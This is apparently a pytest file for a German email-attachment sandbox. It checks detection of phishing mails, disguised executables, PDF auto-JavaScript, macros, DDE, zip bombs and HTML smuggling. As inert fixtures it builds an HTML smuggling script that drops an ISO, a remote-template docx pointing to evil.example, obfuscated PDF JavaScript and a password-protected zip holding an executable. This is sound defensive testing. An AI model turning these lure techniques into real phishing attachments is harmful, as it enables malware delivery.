"""What the analysis must recognise – and what it must leave alone."""

import zlib

from conftest import EICAR, FIXTURES, PDF_AUTO_JS, clean_mail, codes, make_zip, mark_zip_encrypted, phishing_mail

from mailsandbox.analysis.filetype import name_findings, sniff
from mailsandbox.findings import all_findings, compute_verdict


def verdict(node):
    return compute_verdict(all_findings(node))["level"]


# -- file types and names ---------------------------------------------------

def test_sniff_goes_by_content_not_name():
    assert sniff(b"MZ\x90\x00" + b"\x00" * 60).kind == "pe"
    assert sniff(b"%PDF-1.7\n").kind == "pdf"
    assert sniff(make_zip({"a.txt": b"x"})).kind == "zip"
    assert sniff(make_zip({"[Content_Types].xml": b"", "word/document.xml": b""})).kind == "docx"
    assert sniff(b"<!DOCTYPE html><html></html>").kind == "html"
    assert sniff(clean_mail()).kind == "eml"
    assert sniff(b"Hallo Welt\n").kind == "text"
    assert sniff((FIXTURES / "strangeDate.msg").read_bytes()).kind == "msg"
    assert sniff((FIXTURES / "autostart-macro.xls").read_bytes()).kind == "xls"


def test_disguised_executables_are_critical():
    pe = sniff(b"MZ" + b"\x00" * 64)
    assert {f["code"] for f in name_findings("Rechnung.pdf", pe)} == {"type.disguised-executable"}
    assert "name.double-extension" in {f["code"] for f in name_findings("Rechnung.pdf.exe", pe)}
    assert "name.bidi" in {f["code"] for f in name_findings("Rechnung\u202efdp.exe", pe)}
    assert all(f["severity"] == "critical" for f in name_findings("Rechnung.pdf", pe))


def test_honest_files_raise_nothing():
    assert name_findings("bericht.pdf", sniff(b"%PDF-1.7\n")) == []
    assert name_findings("notiz.txt", sniff(b"Hallo\n")) == []
    assert name_findings("archiv.v2.zip", sniff(make_zip({"a.txt": b"x"}))) == []


# -- whole mails --------------------------------------------------------------

def test_phishing_mail_is_malicious(analyze):
    root = analyze(phishing_mail(), "mail.eml")
    found = codes(root)
    assert {
        "mail.display-name-spoof", "mail.dmarc-fail", "mail.reply-to-mismatch", "mail.password-form",
        "link.text-mismatch", "link.ip-host", "yara.EICAR_Testdatei", "name.double-extension",
        "pdf.auto-javascript",
    } <= found
    assert verdict(root) == "malicious"
    assert root["email"]["auth"] == {"spf": "fail", "dkim": "none", "dmarc": "fail"}
    # The archive was unpacked and its members analysed individually.
    archive = next(c for c in root["children"] if c["name"] == "Rechnung.zip")
    assert {c["name"] for c in archive["children"]} == {"Rechnung.pdf.exe", "eicar.com"}


def test_clean_mail_stays_clean(analyze):
    root = analyze(clean_mail(), "rechnung.eml")
    assert verdict(root) == "clean"
    assert all(f["severity"] in ("info", "low") for f in all_findings(root))
    assert [link["flags"] for link in root["email"]["links"]] == [[]]


def test_forwarded_mail_is_analysed_recursively(analyze):
    from email.message import EmailMessage

    import email

    outer = EmailMessage()
    outer["From"] = "kollege@firma.example"
    outer["Subject"] = "WG: bitte prüfen"
    outer.set_content("Siehe Anhang.")
    outer.add_attachment(email.message_from_bytes(phishing_mail()))
    root = analyze(outer.as_bytes(), "wg.eml")
    inner = root["children"][0]
    assert inner["type"]["kind"] == "eml" and "email" in inner
    assert "yara.EICAR_Testdatei" in codes(inner)


def test_outlook_msg_is_parsed(analyze):
    root = analyze((FIXTURES / "strangeDate.msg").read_bytes(), "strangeDate.msg")
    assert root["type"]["kind"] == "msg"
    assert root["email"]["headers"]["subject"] == "MSG Test File"
    assert "Outlook" in root["email"]["text"] or root["email"]["text"]
    assert verdict(root) == "clean"


def test_encrypted_archive_with_password_in_body(analyze):
    from email.message import EmailMessage

    msg = EmailMessage()
    msg["From"] = "x@firma.example"
    msg.set_content("Die Rechnung ist geschützt. Passwort: 4711")
    msg.add_attachment(mark_zip_encrypted(make_zip({"Rechnung.exe": b"MZ" + b"\x00" * 50})),
                       maintype="application", subtype="zip", filename="Rechnung.zip")
    root = analyze(msg.as_bytes(), "mail.eml")
    assert {"archive.encrypted", "mail.password-in-body"} <= codes(root)
    assert verdict(root) == "suspicious"


# -- documents ----------------------------------------------------------------

def test_pdf_javascript_hidden_in_compressed_stream(analyze):
    hidden = zlib.compress(b"<</S/JavaScript/JS(app.alert(1))>> <</OpenAction 5 0 R>>")
    pdf = b"%PDF-1.5\n1 0 obj<</Filter/FlateDecode>>\nstream\n" + hidden + b"\nendstream\nendobj\n%%EOF"
    assert "pdf.auto-javascript" in codes(analyze(pdf, "a.pdf"))


def test_pdf_obfuscated_names(analyze):
    pdf = PDF_AUTO_JS.replace(b"/JavaScript", b"/J#61vaScript")
    found = codes(analyze(pdf, "a.pdf"))
    assert {"pdf.obfuscated", "pdf.auto-javascript"} <= found


def test_plain_pdf_has_no_findings(analyze):
    pdf = b"%PDF-1.4\n1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj\ntrailer<</Root 1 0 R>>\n%%EOF"
    assert analyze(pdf, "a.pdf")["findings"] == []


def test_word_dde_field(analyze):
    root = analyze((FIXTURES / "dde-test.docx").read_bytes(), "dde-test.docx")
    dde = next(f for f in root["findings"] if f["code"] == "office.dde")
    assert "cmd.exe" in dde["evidence"][0]


def test_macro_document(analyze):
    root = analyze((FIXTURES / "autostart-macro.xls").read_bytes(), "tabelle.xls")
    macro = next(f for f in root["findings"] if f["code"].startswith("office.macro"))
    assert any("Auto_Open" in e for e in macro["evidence"])
    assert root["preview"]["text_label"] == "Makro-Quelltext"
    assert verdict(root) in ("suspicious", "malicious")


def test_remote_template_injection(analyze):
    rels = (b'<Relationships><Relationship Id="rId1" '
            b'Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" '
            b'Target="http://evil.example/t.dotm" TargetMode="External"/></Relationships>')
    docx = make_zip({"[Content_Types].xml": b"<Types/>", "word/document.xml": b"<w:document/>",
                     "word/_rels/settings.xml.rels": rels})
    root = analyze(docx, "brief.docx")
    assert "office.remote-load" in codes(root)


# -- archives -----------------------------------------------------------------

def test_zip_bomb_is_not_unpacked(analyze):
    root = analyze(make_zip({"gross.bin": b"\x00" * 30_000_000}), "a.zip")
    assert "archive.bomb" in codes(root)
    assert root["children"] == []


def test_nesting_limit(analyze):
    blob = EICAR
    for level in range(10):
        blob = make_zip({f"ebene{level}.zip" if level else "eicar.com": blob})
    root = analyze(blob, "matroschka.zip")
    assert "analysis.too-deep" in codes(root)


def test_html_attachment_with_smuggling(analyze):
    from email.message import EmailMessage

    html = (b"<html><body><script>var d=atob('TVqQ');var b=new Blob([d]);"
            b"var a=document.createElement('a');a.href=URL.createObjectURL(b);"
            b"a.download='Rechnung.iso';a.click();</script></body></html>")
    msg = EmailMessage()
    msg["From"] = "x@firma.example"
    msg.set_content("siehe Anhang")
    msg.add_attachment(html, maintype="text", subtype="html", filename="Rechnung.html")
    found = codes(analyze(msg.as_bytes(), "mail.eml"))
    assert {"yara.HTML_Smuggling", "html.attachment"} <= found


def test_benign_script_content_does_not_trigger_yara(analyze):
    readme = b"Um PowerShell zu starten, tippen Sie powershell ein. Download unter https://example.org\n"
    assert analyze(readme, "liesmich.txt")["findings"] == []
    page = b"<html><body><h1>Newsletter</h1><p>Hallo!</p><a href='https://example.org'>mehr</a></body></html>"
    assert analyze(page, "seite.html")["findings"] == []
